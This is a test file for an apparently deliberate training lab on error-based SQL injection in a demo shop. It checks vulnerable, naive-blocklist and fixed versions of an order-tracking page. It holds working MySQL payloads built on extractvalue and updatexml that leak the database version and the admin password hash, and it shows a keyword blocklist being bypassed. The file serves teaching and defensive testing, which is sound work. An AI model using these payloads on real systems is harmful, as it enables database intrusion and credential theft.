import { test } from "node:test";
import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import { ORIGINS, demoFences, getQuery, readTrace, shopSql } from "./helpers.ts";

const base = (mode: string) => `${ORIGINS.shop}/v/sqli-error-based/${mode}`;
const track = (mode: string, order: string) => getQuery(`${base(mode)}/track`, { order });

/** The page text with the HTML entities the shop's escaper writes turned back into characters. */
const decode = (s: string) => s.replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");

const VERSION = "10014 AND extractvalue(1, concat(0x7e, version()))";
const HASH_FIRST = "10014 AND extractvalue(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')))";
const HASH_REST = "10014 AND extractvalue(1, concat(0x7e, (SELECT substring(password_hash, 26) FROM users WHERE role = 'admin')))";
const UPDATEXML = "10014 AND updatexml(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')), 1)";

/** What a page prints after "XPATH syntax error: ", or undefined. */
const leak = (text: string): string | undefined => /XPATH syntax error: '([^']*)'/.exec(decode(text))?.[1];

test("vulnerable: the order page shows a real order", async () => {
  const r = await track("vulnerable", "10014");
  assert.equal(r.status, 200);
  const text = decode(r.text);
  assert.match(text, /Order #10014/);
  assert.match(text, /Shipped/);
  assert.match(text, /568 SEK/);
  assert.match(r.text, /class="order-card"/);
});

test("vulnerable: ExtractValue leaks the version, then the admin hash in two halves", async () => {
  const version = leak((await track("vulnerable", VERSION)).text);
  assert.match(version ?? "", /^~8\.4\./);
  const first = leak((await track("vulnerable", HASH_FIRST)).text);
  assert.equal(first, "~admin:fa19d0b2cf866d5eb316667e6", "MySQL shows 32 characters of the expression");
  const second = leak((await track("vulnerable", HASH_REST)).text);
  assert.equal(second, "~1745a6e");
  const real = (await shopSql("SELECT password_hash FROM users WHERE username='admin'")).trim();
  assert.equal(first!.slice(7) + second!.slice(1), real);
  assert.equal(real, "fa19d0b2cf866d5eb316667e61745a6e");
  const page = decode((await track("vulnerable", HASH_FIRST)).text);
  assert.match(page, /We couldn't look up that order: XPATH syntax error: '~admin:fa19d0b2cf866d5eb316667e6'/);
  assert.match((await track("vulnerable", HASH_FIRST)).text, /<p class="banner-error" role="alert">/);
});

test("vulnerable: a UNION with NULL in the status and a text total still renders the order card (CR3)", async () => {
  const nul = await track("vulnerable", "0 UNION SELECT 1,2,NULL,4,5");
  assert.equal(nul.status, 200, nul.text);
  assert.match(nul.text, /class="order-card"/);
  assert.match(decode(nul.text), /Order #10001/);
  const text = await track("vulnerable", "0 UNION SELECT 1,2,'Shipped',4,'lots'");
  assert.equal(text.status, 200, text.text);
  assert.match(decode(text.text), /4 items · lots/);
});

test("vulnerable: a lookup emits the exact SQL", async () => {
  const marker = `10014 AND extractvalue(1, concat(0x7e, '${randomUUID()}'))`;
  await track("vulnerable", marker);
  const event = await readTrace("sqli-error-based", (e) => e["kind"] === "sql" && String(e["detail"]).includes(marker));
  assert.ok(String(event["detail"]).includes("WHERE 10000 + id = 10014 AND extractvalue"), JSON.stringify(event));
});

test("naive: the blocklist stops ExtractValue, UpdateXML leaks the same hash", async () => {
  for (const payload of [VERSION, HASH_FIRST, HASH_REST]) {
    const r = await track("naive", payload);
    assert.match(decode(r.text), /Your input contains forbidden words\./);
    assert.equal(leak(r.text), undefined);
  }
  assert.match(decode((await track("naive", "10014")).text), /568 SEK/);
  assert.equal(leak((await track("naive", UPDATEXML)).text), "~admin:fa19d0b2cf866d5eb316667e6");
});

test("fixed: every payload is refused and 10014 still works", async () => {
  for (const payload of [VERSION, HASH_FIRST, HASH_REST, UPDATEXML, "10014 OR 1=1", "1' OR '1'='1"]) {
    const r = await track("fixed", payload);
    const text = decode(r.text);
    assert.match(text, /Order numbers have five digits\./, payload);
    assert.doesNotMatch(text, /XPATH/, payload);
  }
  const ok = decode((await track("fixed", "10014")).text);
  assert.match(ok, /Order #10014/);
  assert.match(ok, /Shipped/);
  assert.match(ok, /568 SEK/);
  assert.match(decode((await track("fixed", "99999")).text), /We couldn't find that order\./);
});

test("an unknown order is a normal page, and the form is served with quiet inputs", async () => {
  assert.match(decode((await track("vulnerable", "10999")).text), /We couldn't find that order\./);
  const form = await (await fetch(`${base("vulnerable")}/track`)).text();
  const input = /<input [^>]*>/.exec(form)?.[0] ?? "";
  assert.match(input, /name="order"/);
  for (const attr of ['autocomplete="off"', "data-1p-ignore", "data-bwignore", 'data-lpignore="true"', 'data-form-type="other"', 'spellcheck="false"']) {
    assert.ok(input.includes(attr), `${input} has ${attr}`);
  }
  assert.match(form, /<a href="\/v\/sqli-error-based\/vulnerable\/track">Track order<\/a>/);
});

test("the header is the same signed in or out", async () => {
  const { postForm, getPage, cookiePair } = await import("./helpers.ts");
  const out = await (await fetch(`${base("fixed")}/track`)).text();
  const login = await postForm(`${base("fixed")}/login`, { customer: "erik.lund", secret: "lingonberry-2021" });
  const cookie = cookiePair(login);
  const account = (await getPage(`${base("fixed")}/account`, cookie)).text;
  assert.match(out, /Track order/);
  assert.match(account, /Track order/);
});

test("the lesson's Demo is the Victim pane only: its victim fences are the payloads these tests send", async () => {
  assert.deepEqual(await demoFences("A03/sql-injection/error-based.md"), [], "no attacker-terminal step");
  assert.deepEqual(await demoFences("A03/sql-injection/error-based.md", "victim"), [VERSION, HASH_FIRST, HASH_REST, HASH_FIRST, UPDATEXML, UPDATEXML]);
  // The second half, as the Track order page shows it in the Victim pane: the seeded hash's tail.
  const page = decode((await track("vulnerable", HASH_REST)).text);
  const real = (await shopSql("SELECT password_hash FROM users WHERE username='admin'")).trim();
  assert.match(page, /<p class="banner-error" role="alert">We couldn't look up that order: XPATH syntax error: '~1745a6e'<\/p>/);
  assert.ok(real.endsWith("1745a6e"), real);
});
